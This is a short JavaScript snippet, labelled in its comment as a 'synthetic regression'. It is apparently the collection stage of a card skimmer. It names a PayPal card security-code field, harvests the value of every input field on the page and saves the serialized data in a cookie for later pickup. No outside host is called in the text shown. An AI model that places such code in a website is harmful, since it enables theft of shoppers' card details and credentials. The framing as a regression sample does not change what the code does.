// Synthetic regression: sweeps every form field, keeps the card security value,
// and stages the serialized form data in a cookie for later pickup.
var $s = {
  'CVV': 'paypal_direct_cc_cid',
  'Data': {},
  SaveAllFields: function () {
    var inputs = document.getElementsByTagName('input');
    for (var i = 0; i < inputs.length; i++) {
      $s.Data[inputs[i].id] = inputs[i].value;
    }
    Cookies.set('$s', JSON.stringify($s.Data));
  }
};
